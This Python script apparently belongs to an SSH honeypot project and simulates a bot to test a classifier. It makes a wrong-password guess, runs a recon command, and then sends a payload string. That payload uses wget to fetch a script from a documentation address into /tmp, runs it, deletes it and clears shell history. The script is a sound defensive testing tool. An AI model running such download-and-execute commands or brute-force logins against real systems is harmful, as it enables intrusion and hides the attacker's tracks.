"""Bot simulation for the M4 classifier (docs/SPEC.md §7, §10 M4).

Behaves like a typical SSH bot against a local mirage honeypot: a paramiko client
(library banner), a wrong password first (on its own connection, like a brute-forcer:
an auth-only session), then right after login a quick
recon command and a chained download-and-run payload, each in its own exec channel
(``--mode exec``, the default) or typed into a PTY shell as whole lines without any
correction (``--mode shell``). Nothing it sends is ever executed by mirage.

    uv run python scripts/bot_sim.py --password 123456
    uv run python scripts/bot_sim.py --password 123456 --mode shell
    uv run mirage report --list

Only point it at your own honeypot (default 127.0.0.1:2222). The payload URL uses a
documentation address (203.0.113.0/24, RFC 5737): mirage logs it, never fetches it.
"""

from __future__ import annotations

import argparse
import socket
import sys
import time

import paramiko

from mirage.render import escape_terminal

RECON = "uname -a; nproc; cat /proc/cpuinfo | grep name | head -n 1"
PAYLOAD = (
    "cd /tmp || cd /var/tmp; wget -q http://203.0.113.50/bins/x86.sh -O .x; "
    "chmod +x .x; ./.x; rm -f .x; history -c"
)
WRONG_PASSWORD = "bot-sim-wrong"  # noqa: S105 - not a credential: a failed guess


def _read_all(channel: paramiko.Channel, timeout: float) -> tuple[str, int]:
    deadline = time.monotonic() + timeout
    data = b""
    while time.monotonic() < deadline:
        if channel.recv_ready():
            data += channel.recv(65536)
        elif channel.exit_status_ready():
            while channel.recv_ready():
                data += channel.recv(65536)
            break
        else:
            time.sleep(0.01)
    status = channel.recv_exit_status() if channel.exit_status_ready() else -1
    return data.decode("utf-8", "replace"), status


def _run_exec(transport: paramiko.Transport, command: str, timeout: float) -> None:
    channel = transport.open_session()
    channel.settimeout(timeout)
    channel.exec_command(command)
    output, status = _run_output(channel, timeout)
    print(f"$ {command}\n{escape_terminal(output, keep_newlines=True)}[exit {status}]")


def _run_output(channel: paramiko.Channel, timeout: float) -> tuple[str, int]:
    try:
        return _read_all(channel, timeout)
    finally:
        channel.close()


def _run_shell(transport: paramiko.Transport, lines: list[str], timeout: float) -> None:
    channel = transport.open_session()
    channel.settimeout(timeout)
    channel.get_pty(term="xterm", width=80, height=24)
    channel.invoke_shell()
    time.sleep(0.3)  # the banner and the first prompt
    for line in [*lines, "exit"]:
        channel.sendall((line + "\n").encode())  # a whole line per write: no typing
        time.sleep(0.2)
    output, status = _run_output(channel, timeout)
    print(escape_terminal(output.replace("\r", ""), keep_newlines=True))
    print(f"[shell exit {status}]")


def _connect(host: str, port: int, timeout: float) -> paramiko.Transport:
    transport = paramiko.Transport(socket.create_connection((host, port), timeout=timeout))
    transport.start_client(timeout=timeout)
    return transport


def _guess(host: str, port: int, user: str, timeout: float) -> None:
    """A failed guess on its own connection, like a brute-forcer (an auth-only session).

    Not on the main connection: paramiko re-sends the ssh-userauth service request
    for every auth call, which AsyncSSH rejects (OpenSSH accepts it; docs/BACKLOG.md).
    """
    transport = _connect(host, port, timeout)
    try:
        transport.auth_password(user, WRONG_PASSWORD)
    except paramiko.AuthenticationException:
        print("wrong password rejected")
    finally:
        transport.close()


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=2222)
    parser.add_argument("--user", default="root")
    parser.add_argument("--password", required=True, help="a password the honeypot accepts")
    parser.add_argument("--wrong-attempts", type=int, default=1, help="failed guesses first")
    parser.add_argument("--mode", choices=("exec", "shell"), default="exec")
    parser.add_argument("--timeout", type=float, default=30.0)
    args = parser.parse_args(argv)

    try:
        for _ in range(args.wrong_attempts):
            _guess(args.host, args.port, args.user, args.timeout)
    except (paramiko.SSHException, OSError) as exc:
        print(f"error: {escape_terminal(str(exc))}", file=sys.stderr)
        return 1
    try:
        transport = _connect(args.host, args.port, args.timeout)
    except (paramiko.SSHException, OSError) as exc:
        print(f"error: {escape_terminal(str(exc))}", file=sys.stderr)
        return 1
    try:
        key = transport.get_remote_server_key()
        version = escape_terminal(transport.remote_version)
        print(f"server {version}, host key {escape_terminal(key.get_name())}")
        transport.auth_password(args.user, args.password)
        if args.mode == "exec":
            _run_exec(transport, RECON, args.timeout)
            _run_exec(transport, PAYLOAD, args.timeout)
        else:
            _run_shell(transport, [RECON, PAYLOAD], args.timeout)
    except (paramiko.SSHException, OSError) as exc:
        print(f"error: {escape_terminal(str(exc))}", file=sys.stderr)
        return 1
    finally:
        transport.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
